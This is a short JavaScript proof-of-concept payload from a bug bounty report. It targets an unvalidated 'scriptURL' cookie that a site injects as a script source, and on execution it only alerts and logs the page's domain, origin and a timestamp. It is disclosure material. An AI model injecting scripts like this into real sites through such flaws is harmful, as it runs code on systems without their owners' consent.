// poc.js — Bug Bounty POC
// Researcher: m4dara
// Vulnerability: Unvalidated scriptURL cookie injected as <script src>
// This script is intentionally harmless — proof of execution only

(function() {
    var domain = document.domain;
    var origin = window.location.origin;
    var ts = new Date().toISOString();
    
    var msg = [
        "=== BUG BOUNTY POC ===",
        "Researcher : m4dara",
        "Domain     : " + domain,
        "Origin     : " + origin,
        "Timestamp  : " + ts,
        "====================="
    ].join("\n");

    alert(msg);
    console.log("[m4dara-poc] Executed on: " + origin + " at " + ts);
})();